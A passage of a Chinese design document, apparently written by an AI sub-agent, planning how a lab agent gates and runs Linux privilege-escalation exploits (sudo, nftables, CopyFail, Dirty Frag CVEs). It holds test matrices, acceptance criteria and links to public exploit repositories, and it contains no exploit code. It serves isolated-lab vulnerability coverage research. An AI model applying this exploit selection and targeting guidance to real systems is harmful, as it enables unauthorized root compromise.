| 3 | **CVE-2026-31431 CopyFail（2.25d）** | 最新、最确定性、不 panic 的内核 LPE；第二首选 | 只需 `algif_aead_available`；跨四家发行版；演示效果最好 |
| 4 | CVE-2025-32463（2.25d） | 补全 sudo 家族；验证 `sudoers_allows_chroot` best-effort 语义 | 依赖靶场 sudoers 策略门配置，可与 3 并行 |
| 5 | CVE-2026-43284/43500 Dirty Frag（4.3d） | 两条 Entry + 链式 harness；验证 AnyOf 与"变体回退" | 需要 `RequiredConfigAnyOf` 与模块探测；在 3 之后做可复用 AF_ALG/模块探测经验 |
| 6 | CVE-2026-23111（4.5d） | 补全内核 UAF 线；验证 `KernelBranches`/`KernelBase` | 最贵最险，放最后；需要镜像调优（IBT/RANDOM_KMALLOC）与 300s 超时 |
| 7 | P1 三项（6d） | 老镜像覆盖 | 仅在需要旧内核靶场时排期 |

### 5.3 验收口径（DoD）与"假成功"陷阱

每个 harness 的完成定义：

1. `go test ./internal/linuxvuln/... ./internal/agent/...` 全绿；新增 `eligibility_test.go` 用例覆盖 §6 矩阵的每行。
2. 正向：目标镜像上 `local_privesc_check` 的对应候选 verdict 为 eligible 或 unknown（并写明为何 unknown）；`local_privesc_run {"cve":"..."}` 返回 `ok`、`exit_code:0`，`output` 含 `ATOMIC_LAB_PWNED <CVE> uid=0(root)` 与 `ATOMIC_LAB_RESULT {... "root":true ...}`；out-of-band 确认 marker 属主 UID 0 且内容含 `uid=0(root)`。
3. 负向：已修镜像上 verdict=ineligible，且 run 返回 `ERR_HARNESS_FAILED`、`exit_code:2/3`、无 marker；靶场 `dmesg` 干净（或仅在预期项如 1086 出现 panic）。
4. 副作用回收：快照回滚成功；23111 的 `/tmp/rootsh`、DirtyFrag/31431 的 page cache 修改在重启后消失；1086 的 panic 被记录。
5. 报告可复现：`eligibility.reasons`、harness `output` 原文、marker 路径与属主、镜像内核版本与包版本、Agent 开关（`ATOMIC_ENABLE_PRIVESC_RUN=1`）全部留档；不出现任何 token。

**假成功清单（必须写进验收单）**

| 现象 | 原因 | 处置 |
|---|---|---|
| run 返回 `ok`/`exit_code:0` 但 output 无 `ATOMIC_LAB_PWNED`/无 marker | 放了裸 EXP 二进制，stdin=/dev/null → root shell 立即 EOF → EXP 退出 0 | 必须用 wrapper；建议 Agent 对 `exit_code==0` 增加"结构化结果或 marker 必存在"校验 |
| marker 存在但属主非 0 | wrapper 里命令没在 root shell 里执行（例如 EXP 没起来） | wrapper 必须 `stat -c %u` 校验 = 0 且 `grep uid=0(root)` |
| marker 内容是 `uid=1000(...)` | 同上 | 同上 |
| `eligibility.verdict == "ineligible"` 但 run 成功 | 门控数据缺（如缺少发行版回移值）或 AppArmor/userns 误判 | 修 `DistroFixes`/`ProbeFeatures`；报告注明 |
| `ERR_TIMEOUT` 且无 output | 内核 EXP 超过 60s（23111/DirtyFrag 可能） | 先落 `HarnessTimeoutSec`；不要把超时当"不可利用" |
| Agent 掉线、任务超时、无 TaskResult | 1086 根后 panic 在结果回传前发生 | 查 VM 内 marker + 串口日志；这是预期路径，不是失败 |
| 多次运行后 VM 不稳定 | 23111 RCU 残留 | 每次运行前重启/回滚；不在同一快照上连跑 |

---

## 6. 门控测试矩阵（新增 `eligibility_test.go` fixtures）

| # | Entry | 主机 fixture（HostInfo 关键字段） | 预期 verdict | 断言要点 |
|---:|---|---|---|---|
| 1 | CVE-2021-3156 | ubuntu 20.04；GOARCH amd64；Packages.sudo=`1.8.31-1ubuntu1`；Features.sudo_setuid=true | **eligible** | 包在窗口；低于 1.8.31-1ubuntu1.2；特征真 |
| 2 | CVE-2021-3156 | 同上但 sudo=`1.8.31-1ubuntu1.2` | ineligible | DistroFixes 命中且 ≥ |
| 3 | CVE-2021-3156 | ubuntu 24.04；sudo=`1.8.32-0ubuntu1` | ineligible | PackageFixedSeries 1.8 系列 ≥1.8.32 |
| 4 | CVE-2021-3156 | ubuntu 24.04；sudo=`1.9.5p1-0ubuntu1` | eligible 或 unknown（视 DistroFixes） | 同 1.9 系列 < 1.9.5p2 → 窗口内 |
| 5 | CVE-2021-3156 | ubuntu 24.04；sudo=`1.9.5p2-1` | ineligible | 同 1.9 系列 ≥ 1.9.5p2 |
| 6 | CVE-2021-3156 | ubuntu 24.04；sudo=`1.9.15p5-3ubuntu5` | ineligible | 1.9 系列 ≥ 1.9.5p2（回归修复后不受影响） |
| 7 | CVE-2021-3156 | ubuntu 24.04；Packages 无 sudo | unknown | 包版本未上报 |
| 8 | CVE-2021-3156 | ubuntu 20.04；sudo 在窗口；Features.sudo_setuid=false | ineligible | 特征已上报为假 |
| 9 | CVE-2024-1086 | ubuntu 22.04；kernel `5.15.0-100-generic`；Configs.{USER_NS,NF_TABLES}=true；Features.unprivileged_userns=true | eligible | 低于 DistroFixes 5.15.0-101；6.4 以下不评估 INIT_ON_ALLOC |
| 10 | CVE-2024-1086 | ubuntu 22.04；kernel `5.15.0-101-generic` | ineligible | DistroFixes 命中 ≥ |
| 11 | CVE-2024-1086 | debian 12；kernel `6.1.0-15-amd64`；userns=true；configs 未上报 | unknown | TestedDistros 不含 → unknown（不误判 eligible） |
| 12 | CVE-2024-1086 | ubuntu 23.10；kernel `6.5.0-20-generic`；Configs.INIT_ON_ALLOC_DEFAULT_ON=true | ineligible | ExcludedConfig（≥6.4 生效） |
| 13 | CVE-2025-32463 | ubuntu 24.04；sudo=`1.9.15p5-3ubuntu5`；Features 无 sudoers_allows_chroot | unknown | 包窗口过；特征未上报 |
| 14 | CVE-2025-32463 | 同上 + Features.sudoers_allows_chroot=true | eligible | 特征真 → 全部通过 |
| 15 | CVE-2025-32463 | ubuntu 24.04；sudo=`1.9.15p5-3ubuntu5.24.04.1` | ineligible | DistroFixes 命中 ≥ |
| 16 | CVE-2025-32463 | ubuntu 22.04；sudo=`1.9.5p2-3ubuntu2` | ineligible | 低于 PackageMin 1.9.14 |
| 17 | CVE-2026-23111 | ubuntu 22.04；KernelRelease `5.15.0-100-generic`；KernelBase `5.15.140`；Configs USER_NS/NF_TABLES=true、IBT=false、RANDOM_KMALLOC=false；userns=true | **eligible** | 分支 5.15 ∈ [5.15.121, 5.15.200)；低于 5.15.0-174 |
| 18 | CVE-2026-23111 | 同 17 但 KernelBase `5.15.200` | ineligible | ≥ Fixed 5.15.200 |
| 19 | CVE-2026-23111 | ubuntu 24.04；KernelBase `6.8.0`；kernel `6.8.0-101-generic`；apparmor 限制开（userns=false） | ineligible | 特征 userns=false |
| 20 | CVE-2026-23111 | ubuntu 24.04；KernelBase `6.8.0`；kernel `6.8.0-101-generic`；userns=true；Configs.IBT 未上报 | unknown | ExcludedConfig 未上报 |
| 21 | CVE-2026-23111 | ubuntu 24.04；kernel `6.8.0-107-generic` | ineligible | DistroFixes 6.8.0-107 命中 |
| 22 | CVE-2026-23111 | debian 12；KernelRelease `6.1.0-27-amd64`；KernelBase `6.1.140`；configs 全真、userns 真 | eligible（看 DistroFixes 是否填 Debian） | 6.1.140 ∈ [6.1.36, 6.1.163) |
| 23 | CVE-2026-31431 | ubuntu 24.04；kernel `6.8.0-101-generic`；Configs.CRYPTO_USER_API_AEAD=true；Features.algif_aead_available=true | eligible | 窗口内、特征真；DistroFixes 未填时保守 eligible |
| 24 | CVE-2026-31431 | 同上但 `algif_aead_available=false` | ineligible | 特征已上报为假 |
| 25 | CVE-2026-31431 | debian 12；kernel `6.1.0-20-amd64`；algif=true；CONFIG 未上报 | unknown | config 未上报 |
| 26 | CVE-2026-31431 | ubuntu 24.04；kernel `6.8.0-101-generic`；algif=true；CONFIG_CRYPTO_USER_API_AEAD=false | ineligible | 必需 config 为假 |
| 27 | CVE-2026-43284 | ubuntu 24.04；KernelBase `6.17.0`；Configs XFRM_USER/USER_NS/INET_ESP=true；userns=true | eligible | AnyOf 命中 INET_ESP；低于 DistroFixes |
| 28 | CVE-2026-43284 | 同 27 但 userns=false（apparmor 限制） | ineligible | 特征为假 |
| 29 | CVE-2026-43284 | 同 27 但 INET_ESP/INET6_ESP 均上报为假 | ineligible | AnyOf 全假 |
| 30 | CVE-2026-43284 | 同 27 但 INET_ESP 未上报、INET6_ESP=true | eligible | AnyOf 至少一真即可 |
| 31 | CVE-2026-43500 | ubuntu 24.04；kernel `6.17.0-23-generic`；Configs.AF_RXRPC/KEYS/CRYPTO_FCRYPT=true；Features.rxrpc_available=true | eligible | 不需 userns |
| 32 | CVE-2026-43500 | rhel 10.1；kernel `6.12.0-124.45.1.el10_1`；Features.rxrpc_available=false | ineligible | 模块不存在 |
| 33 | CVE-2026-43500 | kernel `6.1.200`（基础版本）+ base≥6.1.194 | ineligible | KernelFixed 命中 |
| 34 | CVE-2026-43500 | kernel `5.4.270` | ineligible（需 KernelFixed 同序列无项 → 取决于设计） | 建议：低于 KernelMin 5.3？5.4>5.3 → 窗口内但 5.4 未修复？**此行为需按 mbox 复核 5.4 分支是否受影响**；若未列，建议在 `KernelFixed` 加 5.4 的修复号或接受保守 eligible |

> 第 34 行暴露出"KernelFixed 仅列部分分支时，其它 5.x 分支会被保守判为窗口内"的已知偏差——这是现有 `KernelMin/Max/KernelFixed` 设计的固有行为（未列分支不会被判已修）。对 31431 这类"全分支受影响"的条目可接受；对 23111 用 `KernelBranches` 的"未建模分支 → unknown"修正。建议在 `eligibility.go` 注释里写明这一差异。

实现顺序建议：先把 §2.1 的四个字段与 `eligibility_test.go` 的 1–16 行落定（3156/32463 相关），再落 17–22（23111），最后 23–34（31431/DirtyFrag）。每行测试都应是纯函数测试（构造 `HostInfo`），不依赖真实主机。

---

## 7. 来源与证据等级

### 7.1 仓库证据（直接阅读，高）

- `internal/linuxvuln/catalog.go`（Entry 定义 7–54；`supportFor` 56–77；2024-1086 82–111；2025-32463 250–271）
- `internal/linuxvuln/eligibility.go`（HostInfo 33–43；Evaluate 67–303；package window 165–192；config 195–229；features 232–242；DistroFixes 245–276；TestedDistros 279–292；`primaryVersion` 329–340；`compareBound` 548–563；`sameMajorMinor` 568–578；`sameUpstreamPrefix` 594–600）
- `internal/linuxvuln/currenthost_linux.go`（probedConfigs 24–34；watched 包 38–48；probeFeatures 209–220；unprivilegedUsernsAllowed 272–284；sudoers 扫描 295–335；包读取 339–411）
- `internal/linuxvuln/tools.go`（19–60；CVE-2024-1086 40–46）
- `internal/agent/tasks.go`（privescCheck 195–255；候选 208–239；gate 253）
- `internal/agent/privesc_gate.go`（26–39、44–64、123–141）
- `internal/agent/privesc_run.go`（34–44、50–53、89–93、97–110、124–134）
- `internal/agent/agent.go`（Config 字段、caps 339）、`cmd/agent/main.go`（67–68）、`internal/api/api.go`（70–93、384–420、405）、`internal/toxnet/command.go`（222–228）
- `internal/agent/builtin_pwnkit_linux.go`、`builtin_privesc_linux.go`、`builtin_sudo_linux.go`（marker/属主校验的既有范式）

### 7.2 公开资料（一级优先）

| 主题 | URL | 等级/备注 |
|---|---|---|
| sudo 3156 公告 | https://www.sudo.ws/security/advisories/unescape_overflow/ | 一级；版本、自检命令 |
| sudo 3156 分析 | https://blog.qualys.com/vulnerabilities-research/2021/01/26/cve-2021-3156-heap-based-buffer-overflow-in-sudo-baron-samedit | 一级研究 |
| 3156 PoC | https://github.com/blasty/CVE-2021-3156 | 公开 EXP（未在本环境验证） |
| sudo 32463 公告 | https://www.sudo.ws/security/advisories/chroot_bug/ | 一级；1.9.14–1.9.17；回退于 1.9.17p1 |
| sudo 32462 公告 | https://www.sudo.ws/security/advisories/host_any/ | 一级；1.8.8–1.9.17；`-h` 只应配 `-l` |
| sudo 32463 报告者 | https://www.stratascale.com/vulnerability-alert-CVE-2025-32463-sudo-chroot | 一级披露（现重定向至 shi.com） |
| sudoers(5) `Chroot_Spec` | https://www.sudo.ws/docs/man/1.9.16/sudoers.man.pdf ／ https://manpages.debian.org/trixie/sudo/sudoers.5.en.html | `CHROOT=` 与 `*` 的语义 |
| 32463 PoC（多个） | https://github.com/pr0v3rbs/CVE-2025-32463_chwoot ／ https://github.com/K1tt3h/CVE-2025-32463-POC ／ https://github.com/0xdak/CVE-2025-32463_exploit ／ Exploit-DB 52352 | 公开 PoC（未在本环境验证） |
| 2024-1086 | https://github.com/Notselwyn/CVE-2024-1086 ／ https://raw.githubusercontent.com/Notselwyn/CVE-2024-1086/main/README.md ／ https://pwning.tech/nftables/ | 一级 EXP + write-up；版本/副作用原文 |
| 2024-1086 公告 | https://ubuntu.com/security/CVE-2024-1086 ／ USN-6686-1（catalog 注释引用） | 发行版 |
| 23111 mbox | https://git.kernel.org/pub/scm/linux/security/vulns.git/plain/cve/published/2026/CVE-2026-23111.mbox ／ https://lore.kernel.org/linux-cve-announce/2026021300-CVE-2026-23111-9762@gregkh/ | 一级 |
| 23111 发行版/聚合 | https://ubuntu.com/security/CVE-2026-23111 ／ https://osv.dev/vulnerability/CVE-2026-23111 ／ https://www.incibe.es/index.php/en/incibe-cert/early-warning/vulnerabilities/cve-2026-23111 | 中 |
| 23111 公开 EXP | https://github.com/kinokopio/CVE-2026-23111 ／ https://github.com/letsr00t/nft-catchall-uaf ／ https://github.com/Knz-source/CVE-2026-23111-POC-noddlenpottato | 公开 EXP（README 已读 letsr00t；其余仅检索摘要） |
| 23111 研究 | https://blog.exodusintel.com/2026/06/08/off-by-exploiting-a-use-after-free-in-the-linux-kernel ／ https://fuzzinglabs.com/repro-cve-2026-23111 | 二级（检索摘要） |
| 23111 修复 commit | https://github.com/torvalds/linux/commit/f41c5d151078c5348271ffaf8e7410d96f2d82f8 | 一级（letsr00t 引用） |
| CopyFail 披露 | https://copy.fail/ ／ https://xint.io/blog/copy-fail-linux-distributions ／ https://www.openwall.com/lists/oss-security/2026/04/29/23 | 一级 |
| CopyFail CERT | https://kb.cert.org/vuls/id/260001 | 一级公告（已抓全文） |
| CopyFail PoC | https://github.com/theori-io/copy-fail-CVE-2026-31431 | 公开 EXP；sha256 见披露页 |
| CopyFail 修复 commit | https://github.com/torvalds/linux/commit/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5 ／ https://github.com/torvalds/linux/commit/72548b093ee38a6d4f2a19e6ef1948ae05c181f7 | 一级（CERT 引用） |
| CopyFail 发行版 | https://ubuntu.com/blog/copy-fail-vulnerability-fixes-available ／ https://www.suse.com/c/suse-responds-to-the-copy-fail-vulnerability/ | 二级/一级混合 |
| DirtyFrag 披露 | https://github.com/V4bel/dirtyfrag ／ https://raw.githubusercontent.com/V4bel/dirtyfrag/master/assets/write-up.md | 一级（完整 write-up 已读） |
| DirtyFrag CERT | https://kb.cert.org/vuls/id/980487 | 一级公告（已抓全文；Description 与根因不符，仅采信 Solution/References） |
| DirtyFrag 分析 | https://www.tenable.com/blog/dirty-frag-cve-2026-43284-cve-2026-43500-frequently-asked-questions-linux-kernel-lpe | 二级 |
| DirtyFrag 补丁 | https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e62ab75f1d5cdd191dd5f9c77fdff4 ／ ?id=aa54b1d27fe0c2b78e664a34fd0fdf7cd1960d71 | 一级（write-up 引用） |
| 33909 Sequoia | https://www.qualys.com/2021/07/20/cve-2021-33909/sequoia-local-privilege-escalation.txt ／ https://github.com/xsec/CVE-2021-33909 ／ https://security-tracker.debian.org/tracker/CVE-2021-33909 | 一级研究 + 公开 PoC + tracker |
| 0185 | https://github.com/Crusaders-of-Rust/CVE-2022-0185 ／ https://www.willsroot.io/2022/01/cve-2022-0185.html ／ https://nvd.nist.gov/vuln/detail/CVE-2022-0185 | 公开 EXP + 分析 + NVD |
| GameOver(lay) | https://ubuntu.com/security/notices/USN-6250-1 ／ https://www.wiz.io/blog/gameover-lay-ubuntu-overlayfs-vulnerability ／ https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629 ／ Rapid7 PR #19460 | 发行版公告 + 研究 + 公开 PoC + Metasploit 模块 |
| 底稿 | `research/RESEARCH-LINUX-VULNS.md` | 本仓库既有调研（2026-12） |

### 7.3 证据等级与口径冲突清单（落地前必须复核）

| 项 | 本文采用 | 冲突/不确定 | 处置 |
|---|---|---|---|
| CopyFail 引入版本 | CERT/CC：4.17 起（`algif_aead`）；底稿：4.14 起（commit 72548b093ee3） | 两处不一致；72548b093ee3 在 CERT 页是"修复 patch"引用，不是引入 commit | 读 kernel.org `CVE-2026-31431.mbox` 确认；门控暂用 4.17（更保守）。4.14–4.16 的实际暴露面待定 |
| CopyFail 修复 stable 列表 | 底稿 mbox：5.10.254/5.15.204/6.1.170/6.6.137/6.12.85/6.18.22/6.19.12/7.0 | 本文未逐条核 mbox | 落地前逐条核；`DistroFixes` 由运维填 |
| DirtyFrag 根因描述 | V4bel write-up（splice frag 上 in-place 解密） | CERT VU#980487 的 Description 写成"分片/重组不匹配导致越界写"——与补丁/研究不符 | 以 V4bel + 内核补丁为准；CERT 只引 Solution/References |
| DirtyFrag 引入版本 | 43284 ≈4.11；43500 ≈5.3（底稿 mbox） | CERT 笼统"4.10+" | 读两个 mbox 确认；门控取 4.11/5.3（4.10–4.11 差一个小版本，对 5.x 主干判断无影响） |
| DirtyFrag 修复 stable | 43284：5.15.205/206、6.1.171/172 双值；43500：6.1.194 等 | 双值含义（两个 stable 提交？）未核 | 门控取**较晚**值（5.15.206、6.1.172）避免提前判已修；落地核 mbox |
| 32462 影响范围 | sudo.ws：1.8.8–1.9.17 | 底稿写 "<1.9.17p1" | 采用 sudo.ws 原文；底稿待更正 |
| 3156 发行版修复版本 | 参考值（Ubuntu 18.04/20.04、Debian 10、RHEL 7/8） | 来自公开公告记忆/二级，未逐条抓 USN/RHSA | 以 `apt-cache policy sudo`/RHSA 复核后在 `DistroFixes` 填写 |
| GameOver(lay) 修复 ABI | **未填** | USN-6250-1 的具体内核 ABI 本文未抓取 | 落地时从 USN-6250-1 抓取后填 `DistroFixes`；本文不臆造 |
| 23111 各分支回移 tag | 4.19.316、5.4.262、5.10.188、5.15.121、6.1.36、6.3.10、6.4 | letsr00t 明说"除 5.4.262 外多为自己推断" | 以 kernel.org mbox 的 "Affected and fixed versions" 为准；未确认的 Fixed 字段留空（走保守路径） |
| 23111 公开 EXP 的"成功率/覆盖" | kinokopio：Ubuntu 6.8.0-101 → host root；letsr00t：Debian 6.12.5 首次成功 | 两个 EXP 目标不同；Knz-source 为自述 | 验收时按目标镜像选 EXP；不把仓库自述当实测 |
| 31431 "100% reliable / no offsets" | copy.fail 披露方口径 | 属披露方自测；未在本环境验证 | 写进 `Reliability:"high"` 但验收以 VM 实测为准 |

---

## 8. 未决问题与给主代理的建议

1. **字段语义变更要评审**：本文建议新增 `PackageFixedSeries`（不改 `PackageFixed` 单调语义，避免破坏 PwnKit 的 `0.120`），新增 `RequiredConfigAnyOf`/`RequiredFeaturesAnyOf`/`KernelBranches`/`HarnessTimeoutSec`/`ExcludedFeatures`。这些是 `Entry` 的纯增量字段，需在 `eligibility.go` 的 `hasStructuredGate()` 里把新字段计入（否则只有新字段的条目会被判"无结构门控"→ unknown）。
2. **`KernelBase` 的可靠性**：Ubuntu `/proc/version_signature`、Debian `linux-image-<release>` 包版本的解析都在非 root 可读范围内；但 RHEL/SUSE/定制内核可能拿不到基线 → `KernelBranches` 一律 unknown，只能靠 `DistroFixes`（运维填）。这是"保守正确"的代价。
3. **AppArmor userns 修正的副作用**：把 `unprivileged_userns` 在 `apparmor_restrict_unprivileged_userns=1` 时判为 false，会让 Ubuntu 24.04 上 23111/43284 门控直接 ineligible；但若 Agent 运行在已有 profile 允许 userns 的进程里会误判。建议把原始旋钮另存为 `Features["apparmor_restrict_userns"]=true`，`unprivileged_userns` 取"旋钮为 0 且其它 knob 允许"；文档写明取舍。
4. **harness 环境变量/结构化结果解析**属于 `privesc_run.go` 的小改动；需确认不破坏现有内置 harness 与 `privesc_gate_test.go`/`tasks_test.go` 的断言（尤其 `eligibility_note` 文案与 `exit_code` 字段）。
5. **1086 的"结果丢失"是产品语义问题**：是否需要在服务端把"任务超时 + Agent 掉线 + 快照内 marker 存在"识别为成功？本文建议先保持诚实（报告写"harness 已执行、结果未回传、marker 已取证"），不自动把超时计成功。
6. **23111 选哪个 EXP 作为官方 harness 资产**：kinokopio（Ubuntu 6.8 目标）与 letsr00t（Debian 6.12.5，`ibt=off`）目标不同、授权/质量需运维审阅；本文未下载/未执行任何 EXP。建议运维在隔离环境自审后放入 `CVE-2026-23111.d/`，仓库本身不捆绑（延续 `tools.go` 的"不捆绑、自下载"原则）。
7. **DirtyFrag 两条 Entry 的路由**：建议加 `Aliases []string` 到 Entry 并让 `resolvePrivescCVE` 匹配别名，这样 `{"cve":"CVE-2026-43500"}` 可直接复用 43284 的链式 wrapper，不必放两份文件。
8. **是否把 32462 纳入**：本文建议仅 metadata（P2）；若主代理要"sudo 家族全覆盖"，按 §4.4 加一条即可（0.25 人日）。
9. **`local_privesc_check` 候选膨胀**：2026 内核项的内核范围很宽（5.0–7.x），会在几乎所有现代主机上产出 3–4 条低置信候选；建议保留 `Confidence:"low"` 与结构化 `eligibility` 让运维过滤，不改现有"候选不删除"语义。
10. **不泄露 token**：本文没有读取 `~/.config`、环境变量或任何凭据；所有示例中的路径均为靶场内的非敏感路径。

---

*本文件仅用于隔离靶场内的漏洞覆盖研究与防御验证设计；不含利用代码、shellcode 或可直接执行的攻击步骤；公开 PoC 只以名称/链接引用。*

---

## 附：覆盖统计（给主代理的回报要点）

- 文件路径：`Y:\do\atomic-lab\research\DEEP-LINUX-LPE-P0.md`
- P0 深度设计：**7 条主题 / 8 个 CVE 编号** —— CVE-2021-3156、CVE-2024-1086、CVE-2025-32463（含与 CVE-2025-32462 的核实区分）、CVE-2026-23111、CVE-2026-31431、CVE-2026-43284、CVE-2026-43500（Dirty Frag 合并一条）。
- P1 简表：**3 条主题 / 4 个 CVE** —— CVE-2021-33909、CVE-2022-0185、CVE-2023-2640 + CVE-2023-32629；另附 CVE-2025-32462 不在 P1 实现的理由。
- 每条 P0 均含：受影响版本（上游 + 发行版回移 + 证据等级）、利用前提、公开 PoC/EXP 与成熟度（URL + LPE/容器逃逸区分）、利用链与副作用（panic/重试/文件系统）、catalog 元数据草案（Go）、需检测的主机事实、外部 harness 契约（输入/输出/退出码/超时）、Agent payload 与预期返回、隔离靶场镜像、验证步骤与成功信号、检测/缓解。
- 推荐先做：**CVE-2021-3156**（首选，2.5 人日，风险低，影响面最大）与 **CVE-2026-31431 CopyFail**（次选，2.25 人日，确定性/不 panic/跨发行版）；CVE-2024-1086 作为零 catalog 改动的第 0 步验收（1.75 人日，但根后必 panic）。

